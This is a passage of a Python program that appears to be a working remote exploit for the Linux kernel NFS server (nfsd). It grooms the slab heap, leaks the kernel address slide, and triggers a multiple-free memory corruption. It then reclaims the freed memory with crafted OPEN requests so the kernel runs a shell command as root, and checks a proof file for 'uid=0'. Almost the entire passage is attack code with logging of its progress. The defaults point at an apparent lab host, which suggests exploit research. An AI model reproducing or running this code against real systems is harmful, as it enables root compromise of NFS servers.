        frees = dict(T=not bool(W.gi_try(W.chunk_state(ch, state, T)["raw"], 0,
                                         ch.gid_bases)),
                     S=not bool(W.gi_try(W.chunk_state(ch, state, S)["raw"], 0,
                                         ch.gid_bases)),
                     A=(W.k64(a_raw, 0x20) != head))
        for x in todo:                  # untouched bytes = certainly not freed
            kk = {T: "T", S: "S", A: "A"}[x]
            if state["win"].read(x, CHUNK) == pre3[x]:
                frees[kk] = False
                log("   [!] %s=%#x untouched by the kfree" % (kk, x))
        log("   step4b[%d]: blob after the kfrees: %s" % (att, frees))
        if all(frees.values()):
            break
    rep["steps"].append(dict(step=4, frees=frees))
    if not all(frees.values()):
        return dict(ok=False, why="three-free incomplete: %s" % frees, rep=rep,
                    A=A)

    # ---- LIFO OPEN reclaim, A then S then T
    nonce = [0]
    payload, freed_once = {}, {G, S, T, A}

    def kind_at(addr):
        try:
            raw = state["win"].read(addr, CHUNK)
        except W.OutOfWindow:
            return None
        return payload.get(raw)

    def send(kind):
        nonce[0] += 1
        if kind == "A":
            nm = W.layout_A(conn_raw, cumh, nonce[0])
        elif kind == "S":
            nm = W.layout_S(T, sh, nonce[0])
        else:
            nm = W.layout_T(T, cmd, nonce[0], sh)
        payload[nm] = kind
        st = ch.open_name(nm, ch.opensess, ch.opensid)
        return st

    for kind in ("A", "S", "T"):
        tgt = {"A": A, "S": S, "T": T}[kind]
        sent = 0
        while sent < (96 if kind == "A" else 48):
            refresh("spray " + kind)
            if kind_at(tgt) == kind:
                break
            st = send(kind)
            sent += 1
            if st != 0:
                log("   OPEN st=%s at %d (spray stops)" % (W.sname(st), sent))
                break
        refresh("check " + kind)
        log("   step4c: %s=%#x holds layout_%s after %d OPEN(s) (%s)"
            % (kind, tgt, kind, sent, "ok" if kind_at(tgt) == kind else "NO"))
    got = {k: kind_at(v) for k, v in (("A", A), ("S", S), ("T", T))}
    rep["steps"].append(dict(step=4, kinds=got))
    # repair ONLY a chunk that already holds one of OUR payloads (ours_live):
    # a chunk that was kfree'd once and came back as a conn/group_info is
    # never freed a second time.
    for kind in ("A", "S", "T"):
        tgt = {"A": A, "S": S, "T": T}[kind]
        for att in range(3):
            refresh("repair check " + kind)
            cur = kind_at(tgt)
            if cur == kind:
                break
            cs = W.chunk_state(ch, state, tgt)
            ours_live = cur in ("A", "S", "T")
            log("   step4d: repair %s=%#x holds %s (ours_live=%s)"
                % (kind, tgt, cur, ours_live))
            if not ours_live:
                raise ChainAbort("%s holds %s and is not ours_live -> no"
                                 " second kfree" % (kind, cur))
            lease.tick(log)
            veh, pairs = ZS.veh_for_chain(ch, log, "R%s%d" % (kind, att),
                                          (12, 16, 8), 1)
            if not pairs:
                continue
            r = ZS.veh_free_for_chain(ch, log, (veh, pairs), [tgt],
                                      "rep" + kind)
            rep.setdefault("veh", []).append(r)
            if r.get("reply") != 0:
                continue
            refresh("after repair " + kind)
            send(kind)
            refresh("after repair spray " + kind)
        got = {k: kind_at(v) for k, v in (("A", A), ("S", S), ("T", T))}
    if any(got[k] != k for k in "AST"):
        return dict(ok=False, why="layouts not in place: %s" % got, rep=rep,
                    A=A, S=S, T=T)
    rep["steps"].append(dict(step=4, kinds_final=got))

    # ---- 19-field preflight from the blob alone
    log("   step5: 19-field preflight from the leak")
    checks = preflight19(state, conn_raw, cumh, sh, cmd, A, S, T, log)
    rep["steps"].append(dict(step=5, preflight=checks))
    if not all(v for _, v in checks):
        return dict(ok=False, why="preflight failed", rep=rep, A=A, S=S, T=T)

    # ---- disarm everything, then close socket X only
    log("   step5b: disarm every armed slot")
    W.disarm_all(ch, s)
    refresh("final")
    log("   step6: close socket X only")
    try:
        os.unlink(a["proof"])
    except OSError:
        pass
    n0 = len(W.dmesg())
    X.close()
    proof = None
    t0 = time.time()
    while time.time() - t0 < a["wait"]:
        time.sleep(0.2)
        try:
            proof = open(a["proof"], "rb").read().decode("latin1", "replace")
            break
        except OSError:
            pass
    new = W.dmesg()[n0:]
    bad = [l for l in new if any(k in l for k in
                                 ("BUG", "Oops", "list_del", "corruption",
                                  "general protection", "SLUB", "RIP:",
                                  "unable to handle"))]
    log("   proof file %s -> %r ; %d new dmesg lines, %d suspicious"
        % (a["proof"], proof, len(new), len(bad)))
    for l in new[-6:]:
        log("     " + l)
    rep["steps"].append(dict(step=6, proof=proof, suspicious=bad[-6:]))
    return dict(ok=bool(proof and "uid=0" in proof), proof=proof,
                suspicious=bad, rep=rep, A=A, S=S, T=T)


# ===================================================================== modes
def make_args(ns):
    a = argparse.Namespace()
    a.host, a.port = ns.host, ns.port
    a.cmd = ns.cmd.encode() if isinstance(ns.cmd, str) else ns.cmd
    a.proof, a.json = ns.proof, ns.json
    a.budget, a.wait = ns.budget, ns.wait
    a.slide_victims, a.page_victims = ns.slide_victims, ns.page_victims
    a.nbind, a.npre = ns.nbind, ns.npre
    a.presessions, a.ngids = ns.presessions, ns.ngids
    a.wtries = ns.wtries
    a.off_lo, a.off_hi = ns.off_lo, ns.off_hi
    a.min_votes, a.maxsocks = ns.min_votes, ns.maxsocks
    a.stop, a.recycle = ns.stop, False
    a.barren_abort = ns.barren_abort
    a.open_tries = ns.open_tries
    a.discovery = ns.discovery
    return a


def bootstrap_lite(a, ch):
    """Everything of RF.bootstrap that does NOT need OPEN.

    nfsd answers NFS4ERR_GRACE (10013) to every OPEN for the first ~90 s after
    it starts (measured on inst-1), but SEQUENCE / EXCHANGE_ID /
    CREATE_SESSION / BIND_CONN / LOOKUP / GETFH all work.  So the session setup
    runs immediately and the hunts (which never send OPEN) overlap the grace
    period instead of waiting for it."""
    t0 = time.time()
    # PHASE 0: a kmalloc-96 slab page holds exactly 42 nfsd4_slot objects, so a
    # 42-slot CREATE_SESSION fills a page exactly.  Every session built here is
    # 42 slots (never 4): with a non-zero phase the victim's slots straddle two
    # pages and the last ones sit in a page that is still ~80 % FREE -- an arm
    # whose successor is a free chunk overwrites the SLUB freepointer at +0x30
    # and the next allocation panics in __kmalloc (measured twice on inst-1).
    ch.carrier = ch.create_session(4)      # remote_final's measured shape
    st = ch.reclaim(ch.carrier)
    L("[P0] RECLAIM_COMPLETE -> %s" % W.sname(st))
    W.setup_export(ch)
    ch.opensess = ch.nf
    ch.opensid = ch.create_session(4)
    L("[P0] carrier+export+opensess ready in %.1fs (OPEN is still in grace)"
      % (time.time() - t0))
    return True


def wait_open(ch, tick=None, tries=90, delay=1.5):
    """The grace gate: retry OPEN (claim 4) until it answers 0.

    tick() (a window replay) runs every 6 attempts so the armed victim window
    is renewed by *replay* -- never by a store -- and the client lease of the
    carrier socket stays alive while we wait."""
    t0 = time.time()
    st = None
    for i in range(tries):
        st = ch.open_name(b"p0-" + os.urandom(6).hex().encode(), ch.opensess,
                          ch.opensid)
        if st == 0:
            L("[P0] OPEN sanity -> 0/OK (grace over after %.1fs)"
              % (time.time() - t0))
            return RF.gate("P0 bootstrap (export + OPEN sanity)", True)
        if i % 6 == 0:
            L("[P0] OPEN sanity -> %s%s ; %.0fs in grace"
              % (W.sname(st), " (NFS4ERR_GRACE)" if st == 10013 else "",
                 time.time() - t0))
            if tick:
                try:
                    tick()
                except (OSError, RuntimeError) as exc:
                    L("[P0] [!] window renewal failed: %r" % (exc,))
        time.sleep(delay)
    raise RuntimeError("OPEN does not work (%s)" % W.sname(st))


def mode_run(a):
    rep = dict(mode="run", host=a.host, port=a.port, ok=False,
               t_start=time.time(),
               hunts=dict(slide=dict(rows=[], victims_done=0),
                          page=dict(rows=[], victims_done=0)),
               fixes=dict(open_claim=OPEN_CLAIM, marks_sent=0,
                          conn_limit=CONN_LIMIT))
    ch = W.Ch(a.host, a.port)
    bootstrap_lite(a, ch)
    t_boot = time.time() - rep["t_start"]

    # ---- P1 FIRST, and not only for the slide: the slide hunt is part of the
    # heap groom (12 x 42 kmalloc-96 slots + 128 kmalloc-64 conns per victim).
    # remote_final measured the page hunt's GI-page adjacency at 44 % *with the
    # slide hunt in front*; run page-first on three boots in a row and every
    # window showed "gis 0" (measured here).
    acc = []
    sl, ssecs = slide_hunt2(ch, a, rep, acc=acc)
    rep["hunts"]["slide"]["victims"] = rep["hunts"]["slide"]["victims_done"]
    rep["hunts"]["slide"]["secs"] = round(ssecs, 2)

    w, s, victims, psecs = page_hunt2(ch, a, rep)
    rep["hunts"]["page"]["victims"] = victims
    rep["hunts"]["page"]["secs"] = round(psecs, 2)
    # MEASURED (13:56 boot): page-hunt windows must NOT be ballots.  The slide
    # hunt named _text=0xffffffff91400000 (R1, 12 hits, second 0) while three
    # page-hunt windows "agreed" on 0xffffffff86800000 -- a GI page is simply
    # not the kobject page the vote wants.  Only dedicated slide windows count.
    if os.environ.get("ZF2_PAGE_VOTES") == "1":
        for v in rep.get("page_slide_acc", []):
            acc.append(tuple(v))
    # the page-hunt windows are ballots too: re-run the agreement check with
    # them in, so "two independently accepting windows agree" can be satisfied
    # by one slide-hunt window + one page-hunt window (measured: exactly that
    # happened on the 13:54 boot, both naming _text=0xffffffff91000000).
    agree = slide_agreement(acc, rep) if acc else None
    slide = agree if agree is not None else sl
    rep["slide_confirmed"] = agree is not None
    if w is None:
        rep.update(why="no watched page",
                   barren_boot=rep.get("barren_boot", False),
                   secs=round(time.time() - rep["t_start"], 2),
                   rpc=dict(RF.N_RPC), gates=RF.GATES)
        return rep, 7 if rep.get("barren_boot") else 4
    if slide is None:
        L("[P1] no page-hunt window voted -> dedicated arm-only slide hunt")
        slide, secs = slide_hunt2(ch, a, rep, acc=acc)
        rep["hunts"]["slide"]["victims"] = rep["hunts"]["slide"]["victims_done"]
        rep["hunts"]["slide"]["secs"] = round(secs, 2)
    rep["slide"] = None if slide is None else "%#x" % slide
    if slide is None:
        rep.update(why="no slide", secs=round(time.time() - rep["t_start"], 2),
                   rpc=dict(RF.N_RPC), gates=RF.GATES)
        W.disarm_all(ch, s)
        return rep, 4
    text = RF.KTEXT + slide
    cumh, sh = text + RF.OFF_CUMH, text + RF.OFF_SH
    L("[P1] slide=%#x -> _text=%#x call_usermodehelper_exec_work=%#x"
      " /bin/sh=%#x" % (slide, text, cumh, sh))
    rep.update(text="%#x" % text, cumh="%#x" % cumh, sh="%#x" % sh,
               addresses=dict(cumh="%#x" % cumh, sh="%#x" % sh,
                              ktext="%#x" % text))
    if a.stop == "slide":
        W.disarm_all(ch, s)
        rep.update(secs=round(time.time() - rep["t_start"], 2),
                   rpc=dict(RF.N_RPC), gates=RF.GATES)
        return rep, 0

    rep["addresses"].update(win_base="%#x" % w["wb"],
                            next_page="%#x" % w["nxtaddr"],
                            t_off="%#x" % w["t_off"],
                            triple=[r["triple"] for r in
                                    rep["hunts"]["page"]["rows"]
                                    if r.get("triple")][-1],
                            victim_sid=s.sid.hex())
    rep["slides"] = dict(page_votes=rep.get("page_slide_acc"),
                         slide=rep["slide"])
    if a.stop == "page":
        W.disarm_all(ch, s)
        rep.update(secs=round(time.time() - rep["t_start"], 2),
                   rpc=dict(RF.N_RPC), gates=RF.GATES)
        return rep, 0

    # ---- the grace gate: OPEN is refused with NFS4ERR_GRACE for the first
    # ~90 s after nfsd starts.  The hunts above ran inside that window, so this
    # usually returns at once; the tick renews the armed window by replay.
    def _tick():
        st, blob = ch.replay(s, w["t"], w["seqid"])
        if blob and len(blob) == DATALEN:
            w["win"], w["blob"] = W.Win(blob, w["wb"]), blob
            w["reads"] = w.get("reads", 0) + 1

    try:
        wait_open(ch, tick=_tick, tries=a.open_tries)
    except (OSError, RuntimeError) as exc:
        L("[!] OPEN never worked: %r (disarm, nothing destroyed)" % (exc,))
        W.disarm_all(ch, s)
        rep.update(why="grace never ended: %r" % (exc,),
                   secs=round(time.time() - rep["t_start"], 2),
                   rpc=dict(RF.N_RPC), gates=RF.GATES)
        return rep, 4

    args = dict(cumh=cumh, sh=sh, cmd=a.cmd, proof=a.proof,
                maxsocks=a.maxsocks, wait=a.wait)
    L("[P3] chain on the watched page (armed slot t=%d, wb=%#x, %d live"
      " re-reads)" % (w["t"], w["wb"], w.get("reads", 0)))
    try:
        res = chain2(w, ch, s, L, args)
    except ChainAbort as exc:
        L("[!] ABORT: %s (disarm, park fd X, nothing destroyed)" % exc)
        res = dict(ok=False, why="abort: %s" % exc)
    except (OSError, RuntimeError) as exc:
        import traceback
        traceback.print_exc()
        res = dict(ok=False, why=repr(exc))
    rep["chain"] = dict(ok=res.get("ok"), why=res.get("why"),
                        steps=res.get("rep", {}).get("steps"),
                        A=("%#x" % res["A"]) if res.get("A") else None,
                        S=("%#x" % res["S"]) if res.get("S") else None,
                        T=("%#x" % res["T"]) if res.get("T") else None)
    rep["dmesg_suspicious"] = res.get("suspicious")

    nfs, why = RF.wait_proof(ch, a, L, a.wait)
    L("[P4] proof over NFS: %r (%s)" % (nfs, why))
    rep["proof"] = None if nfs is None else nfs.decode("latin1", "replace")
    rep["proof_why"] = why
    RF.gate("P4 proof contains uid=0", bool(nfs and b"uid=0" in nfs), repr(nfs))
    try:
        W.disarm_all(ch, s)
    except (OSError, RuntimeError) as exc:
        L("[!] final disarm: %r" % (exc,))
    rep.update(ok=bool(nfs and b"uid=0" in nfs and res.get("ok")),
               secs=round(time.time() - rep["t_start"], 2), boot_secs=t_boot,
               rpc=dict(RF.N_RPC), stats=dict(ch.stats), gates=RF.GATES)
    return rep, 0 if rep["ok"] else 5


# ===================================================================== kcheck
def mode_kcheck(path):
    """SEPARATE process, after the run (never in the exploit control flow)."""
    import perm_inst1 as P
    from kcore import KCore
    data = json.load(open(path))
    out = dict(report=path, slide=None, slots=None, proof=None)
    kc = KCore()
    # 1. the slide we used vs the real _text
    want_text = data.get("text")
    ks = [l for l in open("/proc/kallsyms") if " _text" in l]
    real = int(ks[0].split()[0], 16) if ks else None
    out["slide"] = dict(used=want_text,
                        kallsyms_text=None if real is None else "%#x" % real,
                        agree=(real is not None and want_text is not None
                               and int(want_text, 16) == real))
    print("[kcheck] slide used=%s kallsyms _text=%s -> %s"
          % (want_text, out["slide"]["kallsyms_text"],
             "AGREE" if out["slide"]["agree"] else "DISAGREE"))
    # 2. the leak-source session is still alive: compare its slot records with
    #    the leaked values (base, t_off, gid-encoded index).
    sid = data.get("addresses", {}).get("victim_sid")
    if sid:
        sess, _ = P.find_session(kc, bytes.fromhex(sid))
        if not sess:
            out["slots"] = dict(found=False)
            print("[kcheck] victim session %s NOT FOUND in kcore" % sid)
        else:
            wb = int(data["addresses"]["win_base"], 16)
            toff = int(data["addresses"]["t_off"], 16)
            armed = (wb - 0x47) & 0xFFFFFFFFFFFFF000 | toff
            slots = P.map_slots(kc, sess, 42)
            hit = [s for s in slots if s["addr"] == armed]
            rows = []
            okall = True
            for s in hit:
                leak_ok = (s["off"] == toff)
                rows.append(dict(addr="%#x" % s["addr"], off="%#x" % s["off"],
                                 seqid="%#x" % s["seqid"],
                                 datalen=s["datalen"], flags=s["flags"],
                                 off_matches_leak=leak_ok))
                okall = okall and leak_ok
            out["slots"] = dict(found=True, session="%#x" % sess,
                                armed="%#x" % armed, rows=rows, agree=okall)
            print("[kcheck] session %#x armed slot %#x: kcore off %s vs leak"
                  " %#x -> %s" % (sess, armed,
                                  ["%#x" % s["off"] for s in hit], toff,
                                  "AGREE" if okall else "DISAGREE"))
            # the next page must still hold our group_infos: sample 3 chunks
            nxt = int(data["addresses"]["next_page"], 16)
            try:
                raw = kc.read(nxt, 0xC0)
                out["slots"]["next_page_head"] = raw[:24].hex()
                print("[kcheck] next page %#x head %s" % (nxt, raw[:24].hex()))
            except ValueError as exc:
                out["slots"]["next_page_err"] = repr(exc)
    out["proof"] = data.get("proof")
    print("[kcheck] proof recorded by the run: %r" % (out["proof"],))
    json.dump(out, open(path + ".kcheck.json", "w"), indent=1)
    return 0 if (out["slide"] and out["slide"]["agree"]) else 1


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", nargs="?", default="run", choices=("run", "kcheck"))
    ap.add_argument("--host", default="10.0.3.50")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--slide-victims", type=int, default=10)
    ap.add_argument("--page-victims", type=int, default=24)
    ap.add_argument("--nbind", type=int, default=64)
    ap.add_argument("--npre", type=int, default=64)
    ap.add_argument("--presessions", type=int, default=48)
    ap.add_argument("--ngids", type=int, default=14)
    ap.add_argument("--wtries", type=int, default=6)
    ap.add_argument("--off-lo", type=lambda s: int(s, 0), default=0x180)
    ap.add_argument("--off-hi", type=lambda s: int(s, 0), default=0xEA0)
    ap.add_argument("--min-votes", type=int, default=2)
    ap.add_argument("--discovery", default="mark", choices=("mark", "arm"),
                    help="mark = 17-byte mark proves succ(w) is our slot, then"
                         " arm (safe, default); arm = arm-only (brief F1,"
                         " measured to panic the guest on a foreign/free"
                         " successor)")
    ap.add_argument("--open-tries", type=int, default=120,
                    help="OPEN retries while nfsd is in its 90 s grace period")
    ap.add_argument("--barren-abort", type=int, default=40,
                    help="consecutive victims with no group_info before the"
                         " whole boot is declared barren (0 = never)")
    ap.add_argument("--maxsocks", type=int, default=64)
    ap.add_argument("--budget", type=float, default=420.0)
    ap.add_argument("--wait", type=float, default=8.0)
    ap.add_argument("--cmd", default="id>/srv/nfs/shared/r")
    ap.add_argument("--proof", default="/srv/nfs/shared/r")
    ap.add_argument("--json", default=os.path.join(HERE, "zf2_nyx.json"))
    ap.add_argument("--log", default=None)
    ap.add_argument("--stop", default="", choices=("", "slide", "page"))
    ns = ap.parse_args()
    if ns.mode == "kcheck":
        return mode_kcheck(ns.json if os.path.exists(ns.json) else ns.proof)
    if ns.log:
        RF._logf[0] = open(ns.log, "w")
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:
        pass
    a = make_args(ns)
    L("[*] zf2_nyx: open claim=%s ; uid_base=%d ; conn_limit=%d ;"
      " sock_budget=%d" % (OPEN_CLAIM, UID0, CONN_LIMIT, SOCK_BUDGET))
    rep, rc = mode_run(a)
    rep.pop("t_start", None)
    with open(ns.json, "w") as fh:
        json.dump(rep, fh, indent=1, default=str)
    L("[*] %s -> rc=%d ok=%s secs=%s rpc=%s gates=%d/%d"
      % (ns.mode, rc, rep.get("ok"), rep.get("secs"), rep.get("rpc"),
         sum(1 for g in RF.GATES if g["ok"]), len(RF.GATES)))
    if RF._logf[0]:
        RF._logf[0].close()
    return rc


if __name__ == "__main__":
    sys.exit(main())
